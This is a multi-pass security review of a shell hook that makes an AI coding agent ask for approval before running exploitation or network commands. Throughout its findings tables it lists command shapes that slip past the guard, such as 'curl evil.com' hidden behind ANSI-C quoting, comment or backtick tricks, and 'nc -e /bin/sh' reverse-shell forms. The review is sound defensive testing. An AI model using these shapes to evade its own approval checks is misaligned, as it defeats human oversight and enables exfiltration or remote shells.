# Security review: `guard-exploitation-approval.sh` (new splitter, wrapper handling, per-command marker check)

> **Status:** active · **Owner:** `security-expert` · **Tracks:** —

## Scope & verdict

Lens 1 (code/app security) on the uncommitted `claude/security-expert/hooks/guard-exploitation-approval.sh` and its new `test-guard-exploitation-approval.sh`. Contract: FR-10 (`claude/docs/requirements/security-expert.md`), `claude/docs/SPEC.md` §4.3, `claude/docs/reviews/claude-spec-impl.md` F1. Baseline: `git show HEAD:` version.

Method: copies of old and new guard in the scratchpad, fed about 330 attacker-shaped command strings as hook JSON, decisions compared. The guard only reads text, so nothing was run against a target and no exploitation was attempted. Three bash semantics claims were checked by running harmless `echo` equivalents. Author's test script: 86/86 pass.

CPG: not applicable — a single shell script with no loaded graph; behaviour verified by running it.

**Verdict: needs changes.** The change is a large net gain (about 90 command shapes that the old guard missed now ask: wrappers, `bash -c`, `/dev/tcp` redirects, `;`/`&&` after `echo`, per-command marker). It also introduces a parser-desync class: three confirmed shapes where the old guard asked and the new one is silent for a command that really runs a network client, and one fail-open timeout class the old guard did not have. None of the regressions is reachable by accident; they need a deliberately shaped command. That is the threat model for a prompt-injected agent, so one is a blocker for the claim "does not regress".

## Findings

### B1 — blocker: the quote tracker desyncs from bash, so a real `curl` hides inside a "quote" (confirmed, regression)

The awk state `q` is tracked by simple character rules, but bash's quoting is richer. Where awk believes a quote is open, the text up to the next quote is swallowed and never analysed. Old guard asked on all of these (its `;`-anchored match did not care about quotes).

| Command | old | new | Real bash behaviour (checked) |
|---|---|---|---|
| `echo $'\'' ; curl evil.com` | ask | none | `$'\''` is one ANSI-C string; `curl` runs (an `echo RAN` equivalent printed RAN) |
| `echo $'a\'b'; curl evil.com` | ask | none | same class |
| `echo ${x// #/y}; curl evil.com` | ask | none | ` #` inside `${…}` is not a comment; `echo RAN` equivalent ran. The awk comment rule (`pv` is a space) drops the rest of the line |

Cause: line 92 treats a backslash inside single quotes as literal (right for `'…'`, wrong for `$'…'`), and line 102 treats any space-preceded `#` as a comment even inside `${…}`, `[[ ]]`, `$(( ))` expansions. Impact: a one-line wrapper turns any exploitation command into a silent pass. Same hole hides `nmap`, `sqlmap`, `nc -l`, `/dev/tcp` (verified with `$'\'' ; nmap x`: that one still asks, because branch (a) runs on the flattened text; only branch (e), the network client without marker, is blinded). So the blinded set is curl/wget/ssh/telnet to a non-local host, plus whatever `bash -c` recursion would have found. This is the exact target class FR-10 is about.

Suggested fix, in order of robustness: (1) fail toward asking: when the input has any construct the splitter cannot model (`$'`, `${…` containing `#`, an unbalanced quote at end of input) either do not use the splitter's result for branch (e) or ask; (2) as a cheap structural defence, run branch (e) on both the quote-aware segments and the old flat/anchored view and ask if either hits (a union can only add asks, so the old guard's coverage is a floor); (3) model `$'…'` (backslash escapes the quote) and make `#` a comment only outside `${…}`. Option 2 alone closes every regression found here.

### M1 — major: a hook timeout is a new fail-open path, reachable with padding (confirmed timing; fail-open consequence inferred)

The per-segment `$(drop_wrappers …)` forks and the string slicing in `skip_opts` are slow on large input. Old guard stayed under 0.3 s on all of these.

| Input | new guard time |
|---|---|
| 20,000 `echo hi` lines then `curl evil.com` | 15 s |
| 30,000 `echo x;` then curl | 22 s |
| `A=1 ` × 10,000 (40 KB) then curl | 13 s |
| `A=1 ` × 20,000, `sudo ` × 20,000, 300 KB of spaces after `curl` | over 30 s (my cutoff) |

No `timeout:` is set on the hook in `security-expert.md` frontmatter, so the harness default applies. A hook that times out is a non-blocking error: the command proceeds. I did not verify the harness timeout value or its precise fail-open behaviour, so treat the exploit as theoretical-but-cheap (40 KB of padding is enough to cost 13 s; the default I could not confirm). The header says "fail-open … if nothing parses" but does not list a timeout.

Suggested fix: bound the work, e.g. skip segmentation and ask when `${#haystack}` exceeds a few KB or the segment count exceeds a few hundred (asking on a huge command is the safe direction); make `drop_wrappers` cap its iterations; set an explicit `timeout:` in the frontmatter below the harness limit and make the script itself exit with `ask` before it (a `timeout 5 …` self-wrap that emits `ask` on expiry).

### M2 — major: `bash -c` recursion misses nested and option-bearing forms the header implies it covers (confirmed)

- Depth 2 with ordinary shell quoting is silent: `bash -c 'bash -c '"'"'curl evil.com'"'"''` gives none, as do depth 3 to 5. Only mixed `'…"…"…'` quoting works. Cause: line 191 cuts the argument at the last quote of any kind, which breaks `'"'"'` escaping. The header says "to depth 3".
- `bash -o pipefail -c '…'` (an option with an argument before `-c`) is silent (old: silent too).
- `su -c`, `script -c`, `env -S`, `find -exec`, `flock`, `watch`, `parallel`, `stdbuf`, `busybox`, `chroot`, `unshare`, `nsenter`, `docker exec`, `exec -a x` all silent. The first group are wrapper-like and one-line additions or honest list entries.

Suggested fix: say in the header that nested quoting is only partly followed, or decode the quoted argument properly; add `su|script|flock|watch|parallel|stdbuf|busybox|find -exec` to the wrapper list or to the residual list.

### m1 — minor: marker spoofing is unchanged, but the author's list is thinner than the real surface (confirmed)

Old and new both stay silent on `curl evil.com/?r=localhost`, `curl localhost.evil.com`, `curl http://127.0.0.1.evil.com/`, `curl http://localhost@evil.com/`, `curl -H 'Host: localhost' http://evil.com`, `curl --resolve evil.com:80:127.0.0.1 http://evil.com`, `curl -x localhost:3128 evil.com`. The residual list names only the first two shapes. The userinfo form and Host header form are the cheapest accidental spoofs (an agent adding a header "to test locally"). Per-command scoping does strictly improve things: `curl evil.com; echo localhost`, `echo localhost; curl evil.com`, a `# localhost` comment and `curl evil.com | grep localhost` now ask, where the old guard silently passed. No case was found where a marker spoof passes under the new guard but asked under the old one; all new silences in B1 are parser desync, not marker related.

Suggested fix: extract the host from the URL argument and compare it exactly (`localhost`, `127.0.0.1`, `[::1]`, `0.0.0.0`, `host.docker.internal`, with optional port), asking on anything it cannot parse. Otherwise list userinfo, `Host:`/`--resolve`/proxy as spoofs in the residual list.

### m2 — minor: false-negative on benign-looking edge cases the new parser handles by design (informational)

Heredoc bodies, comments, `echo curl`, `grep -rn curl`, `man curl` are silent as intended; matches the contract. Unterminated-quote input (`echo ' ; curl evil.com`) went from ask to silent, but bash itself rejects such input, so nothing runs; it is harmless unless the next line closes the quote, which falls under B1.

### n1 — nit: the test script has no case for any B1 shape or for oversized input

Its 86 cases pass, but none plant `$'\''`, `${x// #/y}`, a nested `bash -c`, `-o pipefail -c`, or a size/time bound. This is the "existing suite is evidence of intent, not coverage" case from `claude/security-expert/security-expert.md`. Add the table in B1/M2 as expected-`ask` cases; they will fail until fixed, which is the point.

## Injection into the hook through command text (checked, none found)

No `eval`, no unquoted expansion of command text in the shell. Text only reaches `printf '%s'`, `read -r`, here-strings, `grep -E` on stdin, `sed -nE` on stdin and `case` patterns (glob characters in a token are only data). The `ask` JSON uses a constant message, so quotes in the command cannot break the output. Option-like tokens such as `-e`/`--` cannot be consumed as options by `grep`/`sed` because the text arrives on stdin. Loops in `drop_wrappers`/`skip_opts` always consume a token; `sudo`, `timeout`, `xargs -n`, `env -`, `nice -`, `exec`, `sudo -u` alone terminate normally and fail open to silent, same as the old guard. Crash class: exit code 0 on every input tried, including 1 MB lines, 5,000 nested parentheses and 5,000 quotes.

## What the guard still cannot catch, and the author's residual list

The header list (variable/alias expansion, function wrappers, string building and encodings, interpreters, heredoc or pipe to a shell, `docker exec`, unlisted clients, marker spoof) is honest as far as it goes. Missing from it, all confirmed silent:
- the B1 parser-desync forms and the M1 timeout path (new to this version);
- `echo 'curl evil.com' | bash`, `bash <<<'…'` (listed as "pipe fed to a shell", ok);
- `coproc`, `su -c`, `script -c`, `find -exec`, `watch`, `parallel`, `flock`, `stdbuf`, `busybox wget`, `chroot`/`unshare`/`nsenter`, `exec -a`, `ssh localhost '…curl evil…'` (marker satisfied by the ssh host, nested payload unseen), `bash -o X -c`, nesting past depth 1 with `'"'"'` quoting;
- `\curl`, `'curl'`, `c\url` (quote/escape inside the verb; partly under "string building");
- unlisted network clients: `nc evil.com 80` (no flag), `socat`, `openssl s_client`, `aria2c`, `git clone`, `dig`, `ping`, language runtimes (listed generally);
- WebFetch is unwatched (already stated).

The list is honest but not complete, and it asserts parser behaviour (quote-aware, `${…}`-safe by implication, depth 3) that B1 and M2 contradict.

## What's solid

- Per-command marker scoping is a real improvement and found no new marker-spoof silence relative to the old guard.
- Branch (d) widened from `/dev/tcp` plus redirect to any `/dev/tcp|udp/` path (closes the SPEC §4.3/F1 gap).
- Wrapper stripping, `sh -c`/`eval` single-level handling, comment and heredoc handling behave as documented on ordinary input; 86 tests pass.
- Branches (a)-(d) run on flattened text and are unaffected by splitter desync, so named tools and listeners keep asking.
- No injection path, no crash, exit 0 everywhere.

## Open questions

1. What is the harness default hook timeout and is a timed-out PreToolUse hook really non-blocking? (`cobb`/`skills/agent-standards/claude-code.md`.) M1's severity depends on it.
2. Is a union with the old anchored match acceptable to the author, given its extra false-positive cost on already-over-asking shapes (`echo ';'`-style)? I expect it is.

## Pass 2

Re-tested the revised guard (`GUARD_AWK_SECONDS`, size/segment caps, rewritten single-pass awk, `socat`/`openssl`, host-position marker check) on scratchpad copies with my own corpus: about 500 commands, run old (HEAD) vs new under both gawk 5.2.1 and mawk, plus a differential fuzz against real bash. Nothing ran against a target. Author suite: 233/233.

### Dispositions

- **B1 (quote desync): fixed.** `$'\''`, `$'a\'b'`, `${x// #/y}`, `${x:- #}` all ask now. Differential fuzz: 3 seeds × 3000 random fragment strings, 698 strings where real bash executed a stubbed `curl evil.com`: new guard asked on all 698, none silent (old guard also asked on all; no ask→none).
- **M1 (timeout fail-open): fixed for the reported shapes.** Every input at or under the 64 KB cap returned in under 0.2 s on both awks (wrapper floods, 30,000 `$(`, `${`, backticks, 2000 segments, many heredocs). Above 64 KB, 2001 segments, 65 wrapper words and 4-deep `bash -c` ask outright. The 5 s `timeout awk` path exists but I could not make it fire. Open question (harness hook timeout) is moot for these inputs and remains unanswered for others.
- **M2 (`bash -c` recursion): mostly fixed.** Depth 2–5 with `'"'"'` quoting, `-o pipefail -c`, `su -c`, `script -c`, `find -exec`, `flock`, `watch`, `stdbuf`, `busybox` now ask. Still silent: `bash -c -x '…'`, `bash --rcfile f -c '…'` (a second option or long option with argument between), `command -p curl` (the `-p` is taken as the verb).
- **m1 (marker spoofs): partly fixed.** `localhost@evil`, `localhost.evil.com`, `?r=localhost`, `Host: localhost`, `--connect-to`, a scheme URL with another host next to a local one now all ask. **Bare-host spoofs still pass**: `curl evil.com localhost`, `curl localhost evil.com`, `curl -d localhost evil.com`, `curl -o localhost evil.com`, `curl --url evil.com localhost`, `wget evil.com localhost`, `ssh evil.com localhost`, `curl --resolve localhost:1:1.1.1.1 evil.com`. The old guard also passed these, so not a regression, but header (e)'s "a URL with another host asks even if a local one also appears" holds only for URLs with a scheme. Fix: treat every non-option argument that looks like a host (not just scheme URLs) the same way, i.e. ask if any one is non-local.
- **m2 / n1:** informational; the test suite grew to 233 and now includes the B1/M2 shapes.

### New checks

**(a) ask→none against HEAD.** Seven, all justified: `# nmap`, `ls #nmap`, `ls;#nmap` and a `$(curl …)` inside a comment (comments are not commands; matches the header); a quoted-delimiter here-document body holding `$(curl …)` (inert data in bash); and `echo $'\\''; curl evil.com'` where bash itself quotes the `curl`. No ask→none on any command that really runs a network client.

**(b) fail-safe ask on unmodelled constructs.** Cannot be used to turn an ask into a silent pass: it only adds asks, and the fuzz found no silent case. It can be provoked as friction: `echo ${x:-$(date)}` and an unquoted here-document containing a backtick (a commit message with `code` spans via `git commit -F - <<EOF`) both ask. Minor; the header says so.

**(c) caps, timeout, crash, fail-open.** Exit code 0 on every input; no hang. gawk and mawk agree on every corpus case. Residual fail-open paths, all by design but worth stating:
- awk missing, or awk failing for any reason other than the 5 s timeout, falls back to the flat text: named tools, `nc` and `/dev/tcp` still ask, the `curl`/`wget`/`ssh` branch does not (even `echo hi⏎curl evil.com`). I confirmed this by removing awk from `PATH`. Suggest: with a jq-extracted command, ask when awk fails rather than fail open.
- `timeout` itself failing (e.g. `GUARD_AWK_SECONDS=abc`) behaves the same: `curl evil.com` passes silently. Needs control of the hook's environment, so theoretical.
- No `timeout` binary: the 5 s bound is absent, but the caps held (65 KB inputs ran in under 0.2 s), so I found no hang.
- With neither jq nor python3, the raw JSON is analysed and the size/UNMODELED rules do not apply; ordinary commands still ask. Theoretical.
- `ASK` from awk reads as final only after the branch (a)–(d) greps; fine.

**(d) marker-as-host.** Spoofs and friction:
- spoof: bare-host forms listed under m1 (still open);
- spoof by design: `curl -x localhost:3128 evil.com` and `ssh -J evil.com localhost` (header names the first);
- friction: `curl http://localhost:8000/x -d http://example.com` asks because any scheme URL anywhere counts as a target. Rare; acceptable.

**(e) residual list in the header.** Honest and now close to complete. Missing from it: path-prefixed wrappers (`/usr/bin/env curl evil.com`, `/usr/bin/sudo`, `/usr/bin/timeout` are silent; only a path before the verb itself is handled, and the header's "path prefix is ignored" reads as covering both); `bash -c` with a second option or a long option argument; `command -p`; bare-host spoofs (above); `function f { curl …; }; f` (the "functions" entry covers it); no-awk and failed-timeout fail-open (the header says awk missing or crashing proceeds, which is true but not that a failing `timeout` does).

### Verdict (Pass 2)

**Approve with suggestions.** The blocker and the major findings are closed and verified with real bash as ground truth; no ask→none on a command that runs a network client, no hang, no non-zero exit. Remaining, all minor: bare-host marker spoof, path-prefixed wrappers, `bash -c -x`/`--rcfile`, ask-on-awk-failure instead of fail-open.

## Pass 3

Delta only. Rebuilt my own corpus after the reboot (about 200 shaped commands, old HEAD vs new, gawk and mawk, plus differential fuzzing with real bash and stubbed `curl`/`nc`). Nothing ran against a target. Author suite: 280/0.

### Dispositions of the Pass 2 minors

- **Bare-host marker spoofs:** not fixed, now stated in the header's unmatched list (`curl evil.com localhost`, `-d localhost evil.com`, `--resolve`, proxy forms). Still silent in the new guard; the old guard passed them too. Accepted-and-documented, not closed.
- **Path-prefixed wrappers:** fixed. `/usr/bin/env`, `/usr/bin/sudo`, `/usr/bin/timeout`, `/bin/nice`, `/usr/bin/nohup`, `/usr/bin/xargs`, `/usr/bin/stdbuf` all ask.
- **`bash -c -x`, `--rcfile`:** fixed (also `--init-file`, `-O extglob`, `-x -e -c`, `--noprofile --norc -c`, `-o a -o b -c`). Residual only `bash -c x -c 'curl …'`, which does not execute `curl` in bash.
- **`command -p`:** fixed for `command -p curl` and `command -p /usr/bin/curl`; `command -p -- curl evil.com` is still silent (minor, trivial to add).
- **awk failure:** fixed. Missing awk, awk exit 2, awk exiting 0 with no output, awk printing garbage and `GUARD_AWK_SECONDS=abc` all ask (the (a)/(b) reasons still win). `GUARD_AWK_SECONDS=0` disables the time bound (`timeout 0`), not documented; hook-environment only.
- **Header gaps:** closed except those listed below.

### New risk

**M3 (major, confirmed): per-command `nc` creates an ask→none for a real reverse-shell client.** The splitter breaks a command at `$(`, a backtick and `<(`, so an `nc` word and its flag land in different "simple commands" although bash runs one `nc`. Old guard asked on all of these; new is silent:

| Command | Real effect |
|---|---|
| ``nc `true` -e /bin/sh h 4444`` | nc with `-e`, i.e. a shell-spawning client |
| `nc $(echo) -c sh h 4444` | same, `-c` |
| `nc $(echo -l) 1`, `nc ${F:--l} 1`, `nc <(echo) -l` | listener, flag from a substitution or parameter default |

Only the same-command match is silent; `nc -z h 1; ls -l` and `nc h 1 | grep -l x` are the intended gains and still work. `nc -l1`, `nc -ul 1`, `ncat -klp 1` now ask or stay as before. Suggested fix: for (c), do not use the substitution splits. Take the text from the `nc` word to the next real separator (`;`, `|`, `&&`, `||`, newline outside quotes) with substitutions kept inline, or ask whenever `nc|ncat|netcat` is followed in the same logical command by `$(`, a backtick, `<(` or `${`. The same split does not hurt `curl $(true) evil.com`, which asks (the verb segment has no local host).

**The other two loosenings hold.** Differential fuzz against real bash: 6 seeds (3 gawk, 1 mawk for `curl`; 2 gawk for `nc -l`), 5000 random fragment strings each, 294 + 294 cases where bash really ran the stubbed command: zero silent. A second generator aimed at the loosenings (unquoted/quoted delimiters, `\`, `\\`, `\$(`, backticks, arithmetic and brace nesting, shell openers) gave 66 real-execution cases, one silent (below, minor); the escaped-backtick/`\$(` heredoc shapes that really are inert stay silent and `\\$(curl …)` (live) asks. Arithmetic/brace recursion (`$(( $(curl …) ))`, `${x:-$(curl …)}`, `{a,$(curl …)}`, array subscripts, `let`, `[[ ]]`) all ask on a non-local client; `echo $(( $(date +%s) - 1 ))` and `${x:-$(date)}` now pass silently.

**Ask-on-engine-failure and the unparseable boundary.** Correct for a jq- or python3-parsed payload. Fail-open boundary as stated: `not json …`, truncated JSON, an array/number command, no `command` key all proceed; none can come from the harness. One environment-dependent gap: with neither jq nor python3 installed, a valid payload is analysed as raw JSON text, so the `curl`/`wget` branch is dead (`echo hi && curl evil.com` is silent; the old guard asked on this). Header says "unparseable"; this is "parseable but no parser". Theoretical; suggest asking when neither tool exists.

**Shell-opener here-documents.** `/bin/bash <<'EOF'`, `sh<<'EOF'`, `/usr/bin/env bash`, `sudo bash`, `sudo /bin/bash`, `bash -s`, `bash -`, `source /dev/stdin <<`, `. /dev/stdin <<`, `docker exec -i c sh <<`, `ssh evil.com <<` analyse the body and ask on a non-local `curl`; `ssh localhost <<EOF … ls` stays silent. Misses:
- **m3 (minor, confirmed): an unquoted delimiter's body is analysed raw, but bash expands it first.** `bash <<E⏎\\curl evil.com⏎E` (two backslashes in the body become `\curl`, which runs `curl`) and `c\\⏎url evil.com` are silent. Old guard silent too, so not a regression. Fix: for an unquoted delimiter, apply `\\`→`\`, `\$`, `` \` ``, backslash-newline before analysis, or ask when such a body contains a backslash.
- `source /dev/fd/0 <<`, writing a script with a heredoc and running it (`cat > f <<'EOF'` … `bash f`), `bash < <(…)`: silent. The first two are not in the header's unmatched list.

### Header honesty (Pass 3)

Accurate on everything I tested except: M3 (per-command `nc` claim "word and flag in the same simple command" is true but a substitution splits one command); `nc.traditional -l` / `nc.openbsd -l` are silent (the header's "word must stand alone" does not say that a dotted binary name does not count; the old guard also missed it); the neither-jq-nor-python3 fail-open; running a script written to a file; `source /dev/fd/0`; `command -p --`; `GUARD_AWK_SECONDS=0` disabling the bound.

### Verdict (Pass 3)

**Needs changes (one major).** M3 is a new ask→none on a command that really runs `nc` with `-e`/`-c`/`-l`, the exact reverse-shell shape (c) exists for, and is reachable with a one-token insertion. Everything else is closed or minor (m3, `command -p --`, no-parser fail-open, header gaps). After M3 is fixed and one test per row of the table is added, I would approve with suggestions.

## Pass 4

Delta only. Own corpus rebuilt in the scratchpad, old HEAD vs new, gawk and mawk; fresh fuzz seeds (31–40) against real bash with harmless stubs; nothing ran against a target. Author suite: 307/0.

### Dispositions

- **M3 (`nc` flag split by a substitution): fixed.** ``nc `true` -e /bin/sh h 4444``, `nc $(echo) -c sh h 4444`, `nc $(echo -l) 1`, `nc ${F:--l} 1`, `nc <(echo) -l`, `nc -vlp 1` all ask. Cost, as expected from flat matching: `nc -z h 1; ls -l` and `nc h 1 | grep -l x` ask again (the HEAD behaviour). `nc.traditional -l` stays silent (not in the header's list; suggestion only).
- **m3 (unquoted heredoc backslash): fixed.** `bash <<E` with `\\curl evil.com` or `c\\⏎url` asks; `cat <<E` with backslashes, `bash <<E` with plain text, `bash <<'E'` and `git commit -F - <<EOF` with `\n` stay silent, so the new ask only fires with a shell word or `/dev/stdin`. Sound.
- **`source /dev/fd/0 <<`, `bash /proc/self/fd/0 <<`, `command -p -- curl`:** fixed (ask).
- **Neither jq nor python3:** fixed; `ls`, `curl evil.com` and `echo hi && curl evil.com` all ask. jq-only still passes `ls`.
- **`GUARD_AWK_SECONDS`:** `0` and empty use the default now; `abc` asks. Unparseable payloads proceed, as the header says.

### New finding

**B2 (blocker, confirmed, regression vs HEAD): `)` followed by `#` is treated as a comment start even when the `)` ends a command substitution.** The comment rule accepts `)` before `#` (`pv ~ /[ \t;|&()]/`). That is right for a subshell `(true)#x`, but in bash `$(…)#`, `$((…))#` and `<(…)#` end a word that continues, so `#` is not a comment and the rest of the line runs. The guard discards it as a comment and never analyses it, so every branch goes blind (named tools, `nc`, `/dev/tcp`, curl). Real bash executed the stub in each; old guard asked in each; the new guard is silent:

| Command | old | new (gawk and mawk) |
|---|---|---|
| `echo $(true)#x; curl evil.com` | ask | none |
| `echo $((1))#x; curl evil.com` | ask | none |
| `diff <(true)#x; curl evil.com` | ask | none |
| `echo $(true)#x; hashcat y` (also `nmap`, `nc -l 1`) | ask | none |
| `` ` )))#$(( 1 x`echo ; nc -l 1`` (found by the fuzz, seed 35) | ask | none |

Not affected: `echo "$(true)"#x`, `` `true`#x `` and `${x}#x` still ask. One token (`$(:)#`) in front of any command defeats the whole guard, so this is the same class as the Pass 1 blocker and I would not call it minor. Suggested fix: allow `#` after `)` as a comment only when that `)` closes a plain `(…)` group (the `pd > 0` path), not a `$(`, `$((` or `<(` closer; the simplest safe variant is to drop `)` from the set, which costs a few extra asks on `(cmd)#comment` and never a silent pass. Add the five rows as ask cases.

### Fuzz result (fresh seeds)

- 7 generator runs, 2500 strings each (`curl` gawk ×3 and mawk ×1, `nc -l` gawk ×2 and mawk ×1): about 1,060 strings where bash really ran the stub; silent cases: B2 (two, both through `)#`) and `` `echo curl evil.com`echo `` (the command word produced by a substitution, an indirection the header lists; HEAD is silent on it too).
- Heredoc/arithmetic generator, seeds 38–40: 48 real executions, 0 silent.
- Everything else from Passes 1–3 still holds.

### Suggestions (no new demands)

`nc.traditional`/`nc.openbsd` dotted names; document `GUARD_AWK_SECONDS=abc` asks.

### Verdict (Pass 4)

**Needs changes (one blocker, B2).** All Pass 3 items are closed and the new asks are sound, but the comment rule lets `$(…)#` hide any following command from the guard. Once B2 is fixed and covered by tests, no other blocker or major remains; I would then approve with suggestions.

## Pass 5

Delta only. Fresh seeds 41–60 (20 runs: `curl`, `nc -l 1` and `nmap` generators with new comment fragments such as `$(true)#`, `<(true)#`, `` `true`# ``, `\n#`, plus the heredoc/arithmetic generator, gawk and mawk), real bash with harmless stub functions, old HEAD as the baseline. Nothing ran against a target. Author suite: 318/0.

### Dispositions

- **B2 (`)` then `#`): fixed.** My five rows (`echo $(true)#x; curl evil.com`, `echo $((1))#x; …`, `diff <(true)#x; …`, `…; hashcat y` / `nmap x` / `nc -l 1`, and the seed-35 backtick row) all ask now. `(true)#x; ls` is silent as bash intends.

### New findings (confirmed, regression vs HEAD)

The 20 seeds produced about 1,850 strings where bash really ran a stubbed command. Seven were silent; one of those is not a regression (`/bin/bash <<E` with `$(() )curl evil.com`: HEAD is silent too). The rest reduce to two shapes, both in the comment rule again. HEAD asks on all of these; gawk and mawk are both silent; real bash ran the stub in each.

| Shape | Minimal silent command | Why |
|---|---|---|
| **M4: backslash-newline, then `#`** | ``echo a\⏎#; curl evil.com`` (also `nmap x`, `nc -l 1`, and `]\⏎#;nc -l 1`, `$()\⏎#;nmap x`) | Bash joins the lines, so `#` is glued to `a` and is not a comment; the guard sees `#` as the first character of a line and drops the rest. `echo a \⏎#…` (space before) really is a comment and is correctly silent. |
| **M5: a comment inside backticks** | ``echo `true #x`; curl evil.com`` (also ``x=`ls #c`; curl …``, ``echo `true # x`; nmap x``) | In bash the comment ends at the closing backtick; the guard drops the rest of the line, including the closing backtick and everything after. The same shape inside double quotes and `$(…)` still asks. |

Impact: either shape in front of a command hides every branch (named tools, `nc`, `/dev/tcp`, `curl`), the same effect as B2. M5 is a plausible accidental shape (a backtick substitution with a trailing note), M4 needs deliberate construction. I rate both major, not blocker, because they need a specific construct; they are a regression against HEAD and the brief asks for none.

Suggested fix: (M4) when a line continues a backslash-newline, take `pv` for the next line's first `#` from the last character of the text joined so far, not from line start; simplest safe variant, treat a `#` that follows a continuation as an ordinary character. (M5) track an open backtick substitution and end a comment at its closing backtick, or simply do not start a comment inside backticks (over-asks, never a silent pass). Add the rows above as ask cases and extend the committed fuzz with `\n#` and `` `x #y` `` fragments, which the current 160-command run does not generate.

### Fuzz result

Silent real executions with a stub: 6 of about 1,850 in the nine `curl`/`nc`/`nmap` generator runs that hit them, all M4 or M5; heredoc/arithmetic generator seeds 57–60: 77 real executions, 1 silent, not a regression. No new silent pass in any other family (substitution `#`, `$(`/`<(`/`${`, heredocs, per-command `nc`, wrappers). The header's listed residuals are not counted.

### Verdict (Pass 5)

**Needs changes (two majors, M4 and M5)**, both the same comment-rule family as B2; every earlier blocker and major is closed. After these two are fixed and the fuzz generator extended, nothing blocking remains in what I tested, and I would approve with suggestions.

## Pass 6

Delta only. Fresh seeds 61–80 (16 runs of the `curl`, `nc -l 1` and `nmap` generators, 1500 strings each, plus 4 runs of the heredoc/arithmetic generator, 3000 each; gawk and mawk), with extra comment fragments (`\⏎#`, `` `true #x` ``, `` `ls # y` ``, ` # `, `$(true #x⏎)`, `"`a #b`"`); real bash with stub functions, HEAD as baseline. Nothing ran against a target. Author suite: 323/0.

### Dispositions

- **M4 (`x\⏎#; cmd`): fixed.** `echo a\⏎#; curl evil.com`, `…; nmap x`, `…; nc -l 1`, `]\⏎#;nc -l 1`, `$()\⏎#;nmap x` all ask (gawk and mawk).
- **M5 (comment inside backticks): fixed.** ``echo `true #x`; curl evil.com``, ``x=`ls #c`; curl …``, ``echo `true # x`; nmap x``, ``echo `true #x`;nc -l 1`` all ask.
- Removing comment stripping makes `curl evil.com # localhost` and `curl evil.com #localhost` ask (HEAD passed them: a spoof closed); `curl localhost # evil.com`, `curl http://localhost:8000/x # note` and `echo hi # curl evil.com` stay silent, correct since bash does not run the commented text. Cost: `ls # nmap` asks, as at HEAD.

### Result

About 2,000 strings across the 20 runs where bash really ran a stubbed `curl`, `nc` or `nmap`; heredoc/arithmetic generator: 74 real executions, 0 silent. One silent in the whole set (seed 69): `"`a #b`"curl evil.com//sh`, where the command word is a substitution result glued to `curl` (the header's "string building" residual; HEAD is silent too). No new silent pass versus HEAD.

### Verdict (Pass 6)

**Approve with suggestions.** No blocker or major remains in what I tested; every earlier finding is fixed or in the header's residual list. Suggestions only: keep the committed fuzz generating comment fragments (`\⏎#`, backtick comments, `$(…)#`), since all three late defects came from the comment rule; and mention in the header that removing comment stripping makes a commented tool name or marker ask by design.
